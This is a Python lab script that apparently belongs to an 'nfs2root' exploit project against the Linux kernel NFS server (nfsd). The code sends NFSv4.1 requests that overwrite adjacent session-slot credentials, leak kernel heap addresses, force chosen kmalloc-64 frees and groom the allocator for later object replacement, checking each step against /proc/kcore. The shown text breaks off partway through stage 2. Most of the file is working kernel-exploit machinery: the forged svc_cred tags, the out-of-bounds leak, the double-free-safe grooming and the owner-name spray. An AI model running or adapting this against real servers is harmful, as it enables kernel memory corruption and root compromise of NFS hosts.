#!/usr/bin/env python3
"""reclaim_agent.py -- EMPIRICAL proof-of-ordering for the kmalloc-64 reclaim
path (lab instrument for instance 2 of the nfs2root lab; needs /proc/kcore).

Claim under test
----------------
  N consecutive attacker-known kmalloc-64 group_info chunks of a victim
  session become N nfsd4_conn chunks at the SAME addresses, in ASCENDING
  allocation order, and 3 of them can then be replaced by 64-byte OPEN
  owner-name chunks in a chosen order.

Method
------
Every step is measured twice: through the NFS primitive an attacker would use
(the OOB leak through a forged slot), and from ground truth in /proc/kcore.
The slab instrument below finds a kmalloc cache's slab pages through
struct page and the session object through its sessionid, so every slot, conn
and group_info address used here is exact ground truth -- never a guess.

Stages (--stage N stops after stage N):
  0  EXCHANGE_ID / carrier / RECLAIM_COMPLETE / export fh / OPEN sanity
  1  drain 500 one-slot sessions; victim V (84 slots) primed with distinct
     14-gid AUTH_UNIX creds; leak its slot page; find a run of >= 8 live
     consecutive group_info chunks G0..Gk
  2  vehicle F (84 slots, 0-gid creds so kmalloc-64 gets no noise): forge one
     slot cred per G (cr_group_info=0, cr_principal=G) so DESTROY(F) kfrees
     Gk..G0 in descending address order; verify the SLUB freepointer chain
  3  K CREATE_SESSIONs on ONE fresh socket -> K conns; check G0..Gk
  4  walk xprt->xpt_users and every session's se_conns
  5  free the 2nd/3rd/4th conn (descending address) through a second vehicle,
     then 3 OPENs with unique 64-byte owner names on the stage-3 socket
  6  dmesg / coherence

usage: sudo python3 experiments/reclaim_agent.py 10.0.3.50 [port] [opts]
"""
import argparse
import json
import os
import struct
import subprocess
import sys
import time

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
sys.path.insert(0, ROOT)
sys.path.insert(0, HERE)
import nfs2root_final as F                          # noqa: E402
from kcore import KCore                             # noqa: E402

CHUNK = 0x40          # kmalloc-64 object
SLOT = 0x60           # kmalloc-96 stride (nfsd4_slot is 72 bytes)
CN = 0x40             # sizeof(struct nfsd4_conn)
SE_CONNS = 0x98       # nfsd4_session.se_conns
SE_SLOTS = 0xB0       # nfsd4_session.se_slots (flexible array)
SE_SIZE = 176         # sizeof(struct nfsd4_session)
XPT_USERS = 0x1E0     # svc_xprt.xpt_users (measured on this kernel)
RO_IDT = 0xFFFFFE0000000000
GROUP_INFO = RO_IDT + 8
OP_DESTROY, OP_RECLAIM_COMPLETE = 44, 58
KMALLOC = (8, 16, 32, 64, 96, 128, 192, 256, 512, 1024, 2048, 4096, 8192)


def kcname(cls):
    """sysfs/kmem_cache name of the kmalloc size class"""
    if cls >= 1024:
        return "kmalloc-%dk" % (cls // 1024)
    return "kmalloc-%d" % cls


def kl(b, o):
    return struct.unpack_from("<Q", b, o)[0]


def k32(b, o):
    return struct.unpack_from("<I", b, o)[0]


def canon(p):
    return F.HLO <= p < F.HHI


def swab(x):
    return int.from_bytes(x.to_bytes(8, "little"), "big")


class Log:
    def __init__(self, path):
        self.fh = open(path, "a", buffering=1) if path else None

    def __call__(self, fmt, *a):
        s = fmt % a if a else fmt
        print(s, flush=True)
        if self.fh:
            self.fh.write(s + "\n")


class Slab:
    """Locate a kmalloc cache's slab pages through struct page, and read their
    objects.  Lab instrument (root + /proc/kcore only)."""

    def __init__(self, kc):
        self.kc = kc
        self.sym = {}
        for line in open("/proc/kallsyms"):
            p = line.split()
            if len(p) >= 3:
                self.sym[p[2]] = int(p[0], 16)
        self.vmemmap = kl(kc.read(self.sym["vmemmap_base"], 8), 0)
        self.pageoff = kl(kc.read(self.sym["page_offset_base"], 8), 0)
        self.kcaches = self.sym["kmalloc_caches"]
        mt = 0
        for line in open("/proc/meminfo"):
            if line.startswith("MemTotal"):
                mt = int(line.split()[1]) * 1024
        self.max_pfn = int(mt / 4096 * 1.08) + 0x4000
        self._cache = {}
        self._pages = {}

    def read(self, addr, n):
        """segment-aware /proc/kcore read (the vmemmap range has a gap)"""
        out = []
        while n > 0:
            for lo, hi, off in self.kc.segs:
                if lo <= addr < hi:
                    take = min(n, hi - addr)
                    self.kc.f.seek(off + (addr - lo))
                    out.append(self.kc.f.read(take))
                    addr += take
                    n -= take
                    break
            else:
                nxt = [s[0] for s in self.kc.segs if s[0] > addr]
                if not nxt:
                    raise ValueError("unmapped %#x" % addr)
                take = min(n, min(nxt) - addr)
                out.append(b"\0" * take)
                addr += take
                n -= take
        return b"".join(out)

    def cache(self, name):
        if name in self._cache:
            return self._cache[name]
        found = None
        for t in range(3):
            for i in range(0, 26):
                try:
                    p = kl(self.kc.read(self.kcaches + (t * 32 + i) * 8, 8), 0)
                except ValueError:
                    continue
                if not p or not canon(p):
                    continue
                hdr = self.kc.read(p, 0x100)
                for off in range(0, 0xF8, 8):
                    q = kl(hdr, off)
                    if 0xffffffff80000000 <= q < 0xfffffffff0000000:
                        try:
                            s = self.kc.read(q, 24).split(b"\0")[0]
                        except ValueError:
                            continue
                        if s == name.encode():
                            found = p
                            break
                if found:
                    break
            if found:
                break
        self._cache[name] = found
        return found

    def pages(self, name):
        """[(pfn, va)] of slab pages owned by cache `name`."""
        if name in self._pages:
            return self._pages[name]
        c = self.cache(name)
        out = []
        if c:
            PG_slab = 1 << 9
            step = (1 << 22) // 64
            for start in range(0, self.max_pfn, step):
                n = min(step, self.max_pfn - start)
                try:
                    blob = self.read(self.vmemmap + start * 64, n * 64)
                except ValueError:
                    continue
                for k in range(n):
                    if not (kl(blob, k * 64) & PG_slab):
                        continue
                    if kl(blob, k * 64 + 0x18) != c:
                        continue
                    pfn = start + k
                    out.append((pfn, self.pageoff + pfn * 0x1000))
        self._pages[name] = out
        return out

    def forget(self):
        self._pages = {}

    def params(self, name):
        base = "/sys/kernel/slab/%s" % name

        def rd(f, d=0):
            try:
                return int(open(os.path.join(base, f)).read().split()[0])
            except Exception:
                return d
        return dict(size=rd("object_size", 0), objs=rd("objs_per_slab", 0),
                    order=rd("order", 0))


class Exp:
    # ------------------------------------------------------------------ init
    def __init__(self, a):
        self.a = a
        self.log = Log(a.log)
        self.kc = KCore()
        self.slab = Slab(self.kc)
        self.socks = []
        self.csa = 0
        self.car_seq = 0
        self.carrier = None
        self.conn_map = {}
        self.conn_idx = {}
        self.rep = dict(stage={}, deviations=[], risks=[])
        F.DATALEN = a.datalen
        self.log("S0| vmemmap=%#x page_offset=%#x kmalloc_caches=%#x max_pfn=%d"
                 % (self.slab.vmemmap, self.slab.pageoff, self.slab.kcaches,
                    self.slab.max_pfn))

    # ------------------------------------------------------- kernel reading
    def kread(self, addr, n):
        return self.slab.read(addr, n)

    def hexdump(self, addr, n, what=""):
        try:
            data = self.kread(addr, n)
        except ValueError as e:
            self.log("    [kcore] %#x unreadable (%s)" % (addr, e))
            return
        self.log("    [kcore] %s %#x:" % (what, addr))
        for i in range(0, len(data), 16):
            c = data[i:i + 16]
            self.log("      +%03x  %-47s %s" % (
                i, " ".join("%02x" % b for b in c),
                "".join(chr(b) if 32 <= b < 127 else "." for b in c)))

    def gi_facts(self, p, ng=14):
        """Liveness of a kmalloc-64 group_info chunk: the exact gid pattern is
        the test (kfree() clobbers the chunk, so a freed one cannot match)."""
        if not canon(p) or p % 8:
            return None
        try:
            raw = self.kread(p, 8 + 4 * ng)
        except ValueError:
            return None
        usage, n = struct.unpack_from("<iI", raw, 0)
        if n != ng or not (1 <= usage <= 0xFFFF):
            return None
        gids = struct.unpack_from("<%dI" % ng, raw, 8)
        g0 = gids[0]
        if g0 < 100 or (g0 - 100) % ng:
            return None
        for k in range(ng):
            if gids[k] != g0 + k:
                return None
        return usage, (g0 - 100) // ng, gids

    def slot(self, addr):
        raw = self.kread(addr, SLOT)
        return dict(addr=addr, seqid=k32(raw, 0), status=k32(raw, 4),
                    uid=k32(raw, 8), gid=k32(raw, 12), gi=kl(raw, 0x10),
                    flavor=k32(raw, 0x18), rawp=kl(raw, 0x20),
                    prin=kl(raw, 0x28), targ=kl(raw, 0x30), gss=kl(raw, 0x38),
                    datalen=k32(raw, 0x40),
                    opcnt=struct.unpack_from("<H", raw, 0x44)[0],
                    flags=raw[0x46])

    def conn(self, addr):
        try:
            raw = self.kread(addr, CN)
        except ValueError:
            return None
        xp, ses, cb = kl(raw, 0x10), kl(raw, 0x30), kl(raw, 0x28)
        if not (canon(xp) and canon(ses)):
            return None
        if not (F.MODLO <= cb < F.MODHI):
            return None
        if raw[0x38] > 3:
            return None
        return dict(addr=addr, xp=xp, ses=ses, cb=cb, flags=raw[0x38],
                    pers_n=kl(raw, 0), pers_p=kl(raw, 8),
                    user_n=kl(raw, 0x18), user_p=kl(raw, 0x20))

    # ------------------------------------------------------------- NFS glue
    def new_sock(self):
        nf = F.NFS(self.a.host, self.a.port)
        self.socks.append(nf)
        return nf

    def call(self, nf, ops, tag=b"", flavor=F.AUTH_NULL):
        return nf.call(F.compound(tag, ops), flavor)

    def nullproc(self, nf):
        nf.xid += 1
        msg = (F.p32(nf.xid) + F.p32(0) + F.p32(2) + F.p32(100003) + F.p32(4)
               + F.p32(0) + F.p32(0) + F.p32(0) + F.p32(0) + F.p32(0))
        nf.s.sendall(F.p32(0x80000000 | len(msg)) + msg)
        return nf.recv() is not None

    def create_session(self, nf, slots, cached=F.CACHED):
        self.csa += 1
        r = self.call(nf, [F.create_session(self.clid, self.csa, cached, slots)])
        st, ops = F.walk(r)
        if not ops or ops[0][1]:
            raise RuntimeError("CREATE_SESSION(%d) failed: %s" % (slots, st))
        sid = r[ops[0][2]:ops[0][2] + 16]
        return sid, struct.unpack_from(">I", r, ops[0][2] + 44)[0]

    def prime(self, nf, sid, nslots, uid_base, ngids, gid_base, seqid=1):
        bad = 0
        for i in range(nslots):
            F.CRED[0] = (uid_base + i,
                         [gid_base + ngids * i + k for k in range(ngids)],
                         ("c%03x" % i).encode())
            r = self.call(nf, [F.sequence(sid, seqid, 1, i)], flavor=F.AUTH_UNIX)
            if r is None or F.walk(r)[0] != 0:
                bad += 1
        F.CRED[0] = None
        return bad

    def open_call(self, nf, sid, seqid, name):
        """OPEN(CLAIM_FH|NOCREATE) with a chosen owner name.

        The export is sec=sys, so the OPEN itself must be AUTH_UNIX (AUTH_NULL
        is answered with NFS4ERR_WRONGSEC = 10016).  uid 0 with ZERO
        supplementary gids keeps the request cred in kmalloc-8
        (groups_alloc(0)), so the only kmalloc-64 allocation of the whole
        request is the 64-byte open-owner name.
        """
        F.CRED[0] = (0, [], b"rc")
        try:
            return F.walk(self.call(nf, [F.sequence(sid, seqid, 0, 0),
                                         F.p32(F.OP_PUTFH) + F.opaque(self.fh),
                                         F.open_fh(self.clid, name)],
                                    flavor=F.AUTH_UNIX))[0]
        finally:
            F.CRED[0] = None

    def car_seqid(self):
        self.car_seq += 1
        return self.car_seq

    def destroy(self, sid):
        return F.walk(self.call(self.nf, [F.sequence(self.carrier, self.car_seqid(), 0, 0),
                                          F.p32(OP_DESTROY) + sid]))[0]

    def seq_store(self, sid, slotidx, seqid, tag):
        """One SEQUENCE with cachethis=1: stores [prefix][tag] at slot+0x47,
        so a 64-byte tag lands at (slot+0x60)+7 == the next slot's svc_cred."""
        return F.walk(self.call(self.nf, [F.sequence(sid, seqid, 1, slotidx)],
                                tag=tag))[0]

    def seq_replay(self, sid, slotidx, seqid, flavor=F.AUTH_NULL, cred=None):
        """SEQUENCE whose seqid equals the slot's current sl_seqid: the replay
        path.  (`cred` lets the caller present the replacement cred that
        same_creds() has to match.)"""
        if cred is not None:
            F.CRED[0] = cred
        try:
            return self.call(self.nf, [F.sequence(sid, seqid, 1, slotidx)],
                             flavor=flavor)
        finally:
            F.CRED[0] = None

    def cred_tag(self, gi=0, uid=0x12345678, gid=0, flavor=0, prin=0,
                 targ=0, datalen=0, opcnt=1, flags=0x0E):
        """64-byte tag -> dest+7 .. dest+0x46: a complete forged svc_cred plus
        the slot metadata of the next slot."""
        t = bytearray(64)
        struct.pack_into("<I", t, 1 + 0x00, uid)
        struct.pack_into("<I", t, 1 + 0x04, gid)
        struct.pack_into("<Q", t, 1 + 0x08, gi)
        struct.pack_into("<I", t, 1 + 0x10, flavor)
        struct.pack_into("<Q", t, 1 + 0x18, 0)
        struct.pack_into("<Q", t, 1 + 0x20, prin)
        struct.pack_into("<Q", t, 1 + 0x28, targ)
        struct.pack_into("<Q", t, 1 + 0x30, 0)
        struct.pack_into("<I", t, 57, datalen)
        struct.pack_into("<H", t, 61, opcnt)
        t[63] = flags
        return bytes(t)

    def forge_tag(self, principal, uid=0x12345678, targ=0):
        """64-byte tag -> dest+7 .. dest+0x46 (the *next* slot's svc_cred,
        sl_datalen, sl_opcnt, sl_flags).  tag[i] lands at dest+7+i."""
        t = bytearray(64)
        struct.pack_into("<I", t, 1 + 0x00, uid)         # cr_uid
        struct.pack_into("<I", t, 1 + 0x04, 0)           # cr_gid
        struct.pack_into("<Q", t, 1 + 0x08, 0)           # cr_group_info = 0
        struct.pack_into("<I", t, 1 + 0x10, 0)           # cr_flavor
        struct.pack_into("<Q", t, 1 + 0x18, 0)           # cr_raw_principal
        struct.pack_into("<Q", t, 1 + 0x20, principal)   # cr_principal
        struct.pack_into("<Q", t, 1 + 0x28, targ)        # cr_targ_princ
        struct.pack_into("<Q", t, 1 + 0x30, 0)           # cr_gss_mech
        struct.pack_into("<I", t, 57, 0)                 # sl_datalen
        struct.pack_into("<H", t, 61, 1)                 # sl_opcnt
        t[63] = 0x02 | 0x04 | 0x08                       # CACHETHIS|INIT|CACHED
        return bytes(t)

    # ------------------------------------------------- kernel ground truth
    def find_session(self, sid_bytes, nslots):
        """Locate nfsd4_session by sessionid; return (addr, [slot ptrs])."""
        size = SE_SIZE + 8 * nslots
        cls = next(k for k in KMALLOC if k >= size)
        name = kcname(cls)
        pr = self.slab.params(name)
        span = min(pr['objs'] * pr['size'], 1 << 16) if pr['objs'] else 4096
        for attempt in (0, 1):
            pages = self.slab.pages(name)
            self.log("GT| %s: %d slab pages (span %d)" % (name, len(pages), span))
            for pfn, va in pages:
                img = self.kread(va, span)
                for off in range(0, span, cls):
                    if sid_bytes not in img[off:off + cls]:
                        continue
                    arr = struct.unpack_from("<%dQ" % nslots, img, off + SE_SLOTS)
                    if sum(1 for p in arr if canon(p)) < nslots:
                        continue
                    if not all(((p & 0xfff) % SLOT) == 0 for p in arr):
                        continue
                    return va + off, list(arr)
            self.slab.forget()
        return None, None

    def slot_facts(self, slots):
        return [self.slot(p) for p in slots]

    # --------------------------------------------------------------- stage 0
    def stage0(self):
        L = self.log
        self.nf = self.new_sock()
        r = self.call(self.nf, [F.p32(F.OP_EXCHANGE_ID)
                                + F.p64(int.from_bytes(os.urandom(8), "big"))
                                + F.opaque(b"rc-" + os.urandom(6).hex().encode())
                                + F.p32(0) + F.p32(0) + F.p32(0)])
        st, ops = F.walk(r)
        if not ops or ops[0][1]:
            raise RuntimeError("EXCHANGE_ID failed")
        self.clid = struct.unpack_from(">Q", r, ops[0][2])[0]
        self.carrier, _ = self.create_session(self.nf, 4)
        L("S0| client %016x carrier %s (one control socket)"
          % (self.clid, self.carrier.hex()))
        # RFC5661 18.51.3: without RECLAIM_COMPLETE nfsd4_open() answers
        # NFS4ERR_GRACE for v4.1 sessions before it ever touches the
        # openowner, so no 64-byte owner name would be allocated at all.
        st = F.walk(self.call(self.nf, [F.sequence(self.carrier, self.car_seqid(), 0, 0),
                                        F.p32(OP_RECLAIM_COMPLETE) + F.p32(0)]))[0]
        L("S0| RECLAIM_COMPLETE st=%s" % st)
        if st != 0:
            raise RuntimeError("RECLAIM_COMPLETE failed")
        r = self.call(self.nf, [F.sequence(self.carrier, self.car_seqid(), 0, 0),
                                F.p32(F.OP_PUTROOTFH)]
                      + [F.p32(F.OP_LOOKUP) + F.opaque(x) for x in F.EXPORT]
                      + [F.p32(F.OP_GETFH)], flavor=F.AUTH_UNIX)
        st, ops = F.walk(r)
        self.dirfh = next((r[o + 4:o + 4 + F.u32(r, o)] for n, s, o in ops
                           if n == F.OP_GETFH and not s), None)
        if not self.dirfh:
            raise RuntimeError("export dir not found")
        self.fh = None
        for name in (b"LISEZMOI.txt", b"r"):
            r = self.call(self.nf, [F.sequence(self.carrier, self.car_seqid(), 0, 0),
                                    F.p32(F.OP_PUTFH) + F.opaque(self.dirfh),
                                    F.p32(F.OP_LOOKUP) + F.opaque(name),
                                    F.p32(F.OP_GETFH)], flavor=F.AUTH_UNIX)
            st, ops = F.walk(r)
            self.fh = next((r[o + 4:o + 4 + F.u32(r, o)] for n, s, o in ops
                            if n == F.OP_GETFH and not s), None)
            if self.fh:
                break
        if not self.fh:
            raise RuntimeError("no file handle in the export")
        # the OPEN spray must work: CLAIM_FH | NOCREATE, unique owner
        nm = b"probe-" + os.urandom(8).hex().encode()      # 22 bytes -> kmalloc-32
        st = self.open_call(self.nf, self.carrier, self.car_seqid(), nm)
        L("S0| OPEN sanity (22-byte owner, AUTH_UNIX) st=%s" % st)
        if st != 0:
            raise RuntimeError("OPEN does not work: %s" % st)
        self.rep['stage'][0] = dict(clid="%016x" % self.clid, open_st=st)

    # --------------------------------------------------------------- stage 1
    def stage1(self):
        L = self.log
        a = self.a
        t0 = time.time()
        made = 0
        for i in range(a.drain):
            try:
                self.create_session(self.nf, 1)
                made += 1
            except RuntimeError as e:
                L("S1| drain stopped at %d: %s" % (i, e))
                break
        L("S1| drain: %d one-slot sessions in %.1fs (each = 1 kmalloc-64 conn)"
          % (made, time.time() - t0))
        self.slab.forget()
        vsid, maxreqs = self.create_session(self.nf, a.slots)
        nprime = min(a.slots, maxreqs)
        bad = self.prime(self.nf, vsid, nprime, a.uid1, 14, 100)
        L("S1| victim %s slots=%d maxreqs=%d primed=%d prime_fail=%d"
          % (vsid.hex(), a.slots, maxreqs, nprime, bad))
        self.slab.forget()
        self.vsess, slots = self.find_session(vsid, nprime)
        if not self.vsess:
            raise RuntimeError("victim session not found in kcore")
        facts = self.slot_facts(slots)
        L("S1| ground truth: session @ %#x, %d slots, seqids=%s, %d carry a "
          "live 14-gid group_info"
          % (self.vsess, len(facts), sorted(set(f['seqid'] for f in facts)),
             sum(1 for f in facts if self.gi_facts(f['gi']))))
        pages = {}
        for i, f in enumerate(facts):
            pages.setdefault(f['addr'] & ~0xfff, []).append(i)
        L("S1| the %d slots live in %d kmalloc-96 pages: %s"
          % (len(facts), len(pages),
             ", ".join("%#x:%d" % (p, len(v)) for p, v in sorted(pages.items()))))
        self.log_table("S1-slots",
                       [(i, "%#x" % f['addr'], f['seqid'], "%#x" % f['gi'],
                         f['datalen'], "%#x" % f['flags'])
                        for i, f in enumerate(facts)])
        leak = self.do_leak(vsid, facts)
        self.slab.forget()
        gi_pages = {}
        for f in facts:
            if self.gi_facts(f['gi']):
                gi_pages.setdefault(f['gi'] & ~0xfff, 0)
                gi_pages[f['gi'] & ~0xfff] += 1
        L("S1| the %d live group_infos sit in %d kmalloc-64 pages: %s"
          % (sum(gi_pages.values()), len(gi_pages),
             ", ".join("%#x:%d" % (p, n) for p, n in sorted(gi_pages.items()))))
        best = None
        for page in sorted(gi_pages):
            hits = {}
            for c in range(64):
                s = self.gi_facts(page + c * CHUNK)
                if s:
                    hits[c] = s
            run, cur = [], []
            for c in range(65):
                if c in hits:
                    cur.append(c)
                else:
                    if len(cur) > len(run):
                        run = cur
                    cur = []
            L("S1| kmalloc-64 page %#x: %d/64 chunks are live 14-gid group_infos, "
              "longest consecutive run %d" % (page, len(hits), len(run)))
            if best is None or len(run) > len(best[2]):
                best = (page, hits, run)
        if not best or len(best[2]) < 4:
            raise RuntimeError("no run of live group_info chunks")
        page, hits, run = best
        owner = {f['gi']: i for i, f in enumerate(facts)}
        addrs = [page + c * CHUNK for c in run]
        n = min(len(addrs), a.nfree)
        # prefer a window of chunks no slot references any more (nothing can
        # double-free them later), else fall back to the top of the run
        win = None
        for k in range(len(addrs) - n + 1):
            if all(addrs[k + j] not in owner for j in range(n)):
                win = addrs[k:k + n]
                break
        if win:
            self.G = win
            L("S1| chose an all-orphan window (no slot references these chunks)")
        else:
            self.G = addrs[(len(addrs) - n):] if a.pick_top else addrs[:n]
            self.rep['risks'].append("G window contains slot-referenced chunks")
        L("S1| longest run %d chunks in page %#x ; the %d freed ones: %s"
          % (len(addrs), page, n, " ".join("%#x" % g for g in self.G)))
        for g in self.G:
            s = self.gi_facts(g)
            L("S1|   %#x usage=%s gid_index=%s owner=%s"
              % (g, s[0] if s else None, s[1] if s else None,
                 ("slot[%d]" % owner[g]) if g in owner else "orphan"))
        self.rep['stage'][1] = dict(
            drain=made, vsid=vsid.hex(), session="%#x" % self.vsess,
            slots=len(facts), slot_pages=len(pages), gi_pages=len(gi_pages),
            page="%#x" % page, ours=len(hits), run=len(run),
            G=["%#x" % g for g in self.G], leak=leak)
        self.V = dict(sid=vsid, slots=slots, facts=facts)
        self.log_table("S1-gipage",
                       [(c, "%#x" % (page + c * CHUNK), hits[c][0], hits[c][1])
                        for c in sorted(hits)])

    def do_leak(self, sid, facts):
        """Attacker-visible OOB window.

        A cachethis=1 SEQUENCE on slot j0 stores [32-byte header][64-byte tag]
        at slot_j0+0x47, so the tag lands at (slot_j0+0x60)+7 and rewrites the
        next slot's svc_cred.  The 32-byte header also rewrites that slot's
        sl_seqid/sl_status, so the slot's seqid afterwards is header[0..4]
        (measured with kcore, not guessed).

        The forged cred deliberately points cr_group_info at the destination
        slot's OWN group_info (a live, orphaned-once-the-cred-is-rewritten
        chunk) and uses an AUTH_UNIX shape with exactly that chunk's gids, so
        that the replay's same_creds() matches AND the cred store that
        nfs4svc_encode_compoundres->nfsd4_sequence_done performs afterwards
        frees a chunk nobody else needs.  Planting GROUP_INFO
        (0xfffffe0000000008) there instead is fatal: the same store calls
        put_group_info() -> "lock decl" on the read-only IDT page
        (measured: oops 0003 at nfsd4_sequence_done+0xb4).
        """
        L = self.log
        by_addr = {f['addr']: i for i, f in enumerate(facts)}
        cands = []
        for j0, f in enumerate(facts):
            d = f['addr'] + SLOT
            if d in by_addr:
                n = sum(1 for g in facts if d + 0x47 < g['addr'] < d + 0x47 + self.a.datalen)
                cands.append((-n, j0))
        cands.sort()
        for _n, j0 in cands:
            f = facts[j0]
            d = f['addr'] + SLOT
            di = by_addr[d]
            dst = facts[di]
            if dst['flags'] & 0x01:                      # INUSE: unsafe
                continue
            s = self.gi_facts(dst['gi'])                 # destination's own chunk
            if not s:
                continue
            gids = list(s[2])
            st = self.seq_store(sid, j0, f['seqid'] + 1,
                                self.cred_tag(gi=dst['gi'], uid=0, gid=0, flavor=1,
                                              datalen=self.a.datalen))
            if st != 0:
                continue
            now = self.slot(d)
            if now['gi'] != dst['gi'] or now['datalen'] != self.a.datalen:
                L("LR| [!] store on slot[%d] did not reach %#x (gi=%#x datalen=%d)"
                  % (j0, d, now['gi'], now['datalen']))
                self.rep['deviations'].append("leak store landed elsewhere")
                return None
            L("LR| store slot[%d]@%#x (seqid %d) -> destination slot[%d]@%#x: "
              "cred uid=%d gid=%d flavor=%d gi=%#x datalen=%d ; the stored "
              "header also rewrote its sl_seqid -> %d and sl_status -> %#x"
              % (j0, f['addr'], f['seqid'] + 1, di, d, now['uid'], now['gid'],
                 now['flavor'], now['gi'], now['datalen'], now['seqid'],
                 now['status']))
            r = self.seq_replay(sid, di, now['seqid'], flavor=F.AUTH_UNIX,
                                cred=(0, gids, b"rc"))
            blob = r[-self.a.datalen:] if r and len(r) >= self.a.datalen + 8 else None
            if not blob:
                L("LR| replay of slot[%d] (seqid %d) returned no window (len=%s)"
                  % (di, now['seqid'], len(r) if r else None))
                self.rep['deviations'].append("leak replay returned no window")
                self.seq_store(sid, j0, f['seqid'] + 2, self.forge_tag(0, uid=0x22222222))
                continue
            with open(os.path.join(HERE, "reclaim_blob.bin"), "wb") as fh:
                fh.write(blob)
            out = dict(j0=j0, di=di, dst="%#x" % d, blob=len(blob),
                       window="%#x" % (d + 0x47), seqid_after_store=now['seqid'])
            creds = []
            for o in range(0, len(blob) - 0x20):
                uid = k32(blob, o)
                if not (self.a.uid1 <= uid < self.a.uid1 + 0x100):
                    continue
                if k32(blob, o + 4) != 0 or k32(blob, o + 16) != F.AUTH_UNIX:
                    continue
                gi = kl(blob, o + 8)
                if canon(gi) and gi % 8 == 0:
                    creds.append((o, uid - self.a.uid1, gi))
            truth = set(f['gi'] for f in facts if self.gi_facts(f['gi']))
            out['leaked_slots'] = len(creds)
            out['leaked_live_gi'] = len([1 for _, _, gi in creds if self.gi_facts(gi)])
            out['truth_gi'] = len(truth)
            out['exposed'] = len(truth & set(gi for _, _, gi in creds))
            base = d + 0x47
            out['mismatch'] = [("slot%d" % i, "%#x" % (base + o - 8))
                               for o, i, gi in creds
                               if facts[i]['addr'] != base + o - 8]
            L("LR| window %#x: %d slot creds, %d live group_infos; exposes %d of "
              "the %d ground-truth group_infos; slot-address mismatches=%d"
              % (d + 0x47, len(creds), out['leaked_live_gi'], out['exposed'],
                 out['truth_gi'], len(out['mismatch'])))
            for o, i, gi in creds[:6]:
                L("LR|   blob+%d uid=%d -> group_info %#x ; slot from window %#x "
                  "== kcore slot %#x"
                  % (o, self.a.uid1 + i, gi, base + o - 8, facts[i]['addr']))
            st = self.seq_store(sid, j0, f['seqid'] + 2,
                                self.forge_tag(0, uid=0x22222222))
            now = self.slot(d)
            L("LR| disarm slot[%d]@%#x -> gi=%#x datalen=%d (st=%s)"
              % (di, d, now['gi'], now['datalen'], st))
            out['disarmed'] = (now['gi'] == 0)
            return out
        L("LR| no source slot has a victim slot at +0x60")
        return None

    def log_table(self, name, rows):
        fn = os.path.join(HERE, "reclaim_%s.txt" % name)
        with open(fn, "w") as fh:
            for r in rows:
                fh.write(" ".join(str(x) for x in r) + "\n")

    # --------------------------------------------------------------- stage 2
    def build_vehicle(self, tag, uid_base):
        L = self.log
        a = self.a
        sid, maxreqs = self.create_session(self.nf, a.slots)
        nprime = min(a.slots, maxreqs)
        bad = self.prime(self.nf, sid, nprime, uid_base, 0, 0)
        L("%s| vehicle %s slots=%d primed=%d (0-gid creds: kmalloc-8 group_info, "
          "so no kmalloc-64 noise) fail=%d" % (tag, sid.hex(), nprime, nprime, bad))
        self.slab.forget()
        ses, slots = self.find_session(sid, nprime)
        if not ses:
            raise RuntimeError("%s: session not found" % tag)
        facts = self.slot_facts(slots)
        L("%s| ground truth: session @ %#x, %d slots in %d pages, seqids=%s"
          % (tag, ses, len(facts), len(set(f['addr'] & ~0xfff for f in facts)),
             sorted(set(f['seqid'] for f in facts))))
        by_addr = {f['addr']: i for i, f in enumerate(facts)}
        cand = []
        for j0, f in enumerate(facts):
            d = f['addr'] + SLOT
            if d in by_addr:
                cand.append((d, j0, by_addr[d]))
        cand.sort()
        L("%s| %d usable (source -> destination) pairs: source slot + 0x60 is "
          "another live slot of the same session" % (tag, len(cand)))
        return dict(sid=sid, ses=ses, facts=facts, by_addr=by_addr,
                    cand=cand, uid_base=uid_base)

    def safe_check(self, veh, tag, forged_idx):
        """Refuse to DESTROY unless every slot cred is free-path safe."""
        L = self.log
        bad = []
        for i, f in enumerate(veh['facts']):
            try:
                sl = self.slot(f['addr'])
            except ValueError:
                bad.append((i, "unreadable"))
                continue
            if i not in forged_idx:
                if sl['gi'] != 0:
                    try:
                        usage, ng = struct.unpack_from("<iI", self.kread(sl['gi'], 8), 0)
                    except ValueError:
                        usage, ng = -1, -1
                    if not (1 <= usage <= 0x1000) or ng != 0:
                        bad.append((i, "gi=%#x usage/ngroups=%d/%d"
                                    % (sl['gi'], usage, ng)))
                if sl['rawp'] or sl['targ'] or sl['gss']:
                    bad.append((i, "rawp/targ/gss != 0"))
                if sl['prin'] and not canon(sl['prin']):
                    bad.append((i, "prin=%#x" % sl['prin']))
                if sl['flags'] & 0x01:
                    bad.append((i, "slot INUSE"))
        if bad:
            for b in bad[:12]:
                L("%s| UNSAFE slot[%s]: %s" % (tag, b[0], b[1]))
            self.rep['risks'].append("%s: %d unsafe slots -> refused DESTROY"
                                     % (tag, len(bad)))
            return False
        L("%s| safe_check: all %d slot creds destroy-safe" % (tag, len(veh['facts'])))
        return True

    def forge_principals(self, veh, principals, tag):
        """Plant cr_principal = principals[k] in the k-th *destination index*.

        free_session_slots() frees by ascending slot index and the SLUB
        per-cpu freelist is LIFO, so the destination with the LOWEST index
        must carry the HIGHEST address: the caller passes principals in
        descending address order and the frees then run descending, which
        makes the following allocations ascend.
        """
        L = self.log
        if len(principals) > len(veh['cand']):
            raise RuntimeError("%s: only %d forgeable slots" % (tag, len(veh['cand'])))
        chosen, used = [], set()
        for d, j0, di in veh['cand']:
            if len(chosen) == len(principals):
                break
            if j0 in used or di in used:
                continue
            used.add(j0)
            used.add(di)
            chosen.append((d, j0, di))
        if len(chosen) < len(principals):
            raise RuntimeError("%s: not enough disjoint pairs" % tag)
        chosen.sort(key=lambda x: x[2])                 # free order = ascending index
        plan = []
        for (d, j0, di), prin in zip(chosen, principals):
            plan.append(dict(dst_addr=d, dst_idx=di, src_idx=j0,
                             src_addr=veh['facts'][j0]['addr'], principal=prin,
                             seqid=veh['facts'][j0]['seqid'] + 1))
        for w in plan:
            st = self.seq_store(veh['sid'], w['src_idx'], w['seqid'],
                               self.forge_tag(w['principal']))
            now = self.slot(w['dst_addr'])
            ok = (st == 0 and now['gi'] == 0 and now['prin'] == w['principal']
                  and now['uid'] == 0x12345678)
            L("%s| forge src slot[%d]@%#x (seqid %d) -> dest slot[%d]@%#x "
              "cr_principal=%#x st=%s verify=%s"
              % (tag, w['src_idx'], w['src_addr'], w['seqid'], w['dst_idx'],
                 w['dst_addr'], w['principal'], st, "OK" if ok else "MISMATCH"))
            w['ok'] = ok
        return plan

    def stage2(self):
        L = self.log
        G = self.G
        veh = self.build_vehicle("S2F", 2000)
        principals = list(reversed(G))       # ascending dst address -> descending addr
